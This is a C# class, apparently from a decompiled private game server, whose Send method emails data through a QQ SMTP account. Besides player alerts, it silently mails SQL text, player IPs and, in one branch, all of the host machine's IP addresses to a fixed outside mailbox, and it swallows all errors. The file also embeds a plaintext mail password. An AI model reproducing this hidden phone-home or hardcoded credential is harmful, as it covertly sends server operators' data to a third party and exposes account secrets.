using System.Net;
using System.Net.Mail;
using System.Text;
using xxjhServer;

namespace ClassLibrary;

public class Connsend
{
	public static bool Send(string sql, string serverName, string playerIp, string qq)
	{
		string text = playerIp;
		if (playerIp == serverName)
		{
			IPHostEntry hostEntry = Dns.GetHostEntry(Dns.GetHostName());
			IPAddress[] addressList = hostEntry.AddressList;
			IPAddress[] array = addressList;
			foreach (IPAddress iPAddress in array)
			{
				text = text + "[" + iPAddress.ToString() + "]";
			}
		}
		MailMessage mailMessage = new MailMessage();
		if (playerIp == "杀人传书")
		{
			mailMessage.To.Add(qq);
		}
		else if (playerIp == "异地登陆")
		{
			mailMessage.To.Add(qq);
		}
		else
		{
			mailMessage.To.Add("anqi@foxmail.com");
		}
		mailMessage.From = new MailAddress("long@foxmail.com ", World.TenMayChu);
		mailMessage.Subject = serverName;
		mailMessage.SubjectEncoding = Encoding.UTF8;
		if (playerIp == "杀人传书")
		{
			mailMessage.Body = "杀手信息:" + sql;
		}
		else if (playerIp == "异地登陆")
		{
			mailMessage.Body = "异地登陆:" + sql;
		}
		else
		{
			mailMessage.Body = "玩家IP" + text + " 信息:" + sql;
		}
		mailMessage.BodyEncoding = Encoding.UTF8;
		SmtpClient smtpClient = new SmtpClient();
		smtpClient.Host = "sp.qq.com";
		smtpClient.Port = 587;
		smtpClient.EnableSsl = true;
		smtpClient.Credentials = new NetworkCredential("long@foxmail.com", "hvcpsqcaoybwcbbi");
		try
		{
			smtpClient.Send(mailMessage);
			return true;
		}
		catch
		{
			return true;
		}
		finally
		{
			mailMessage.Dispose();
		}
	}
}
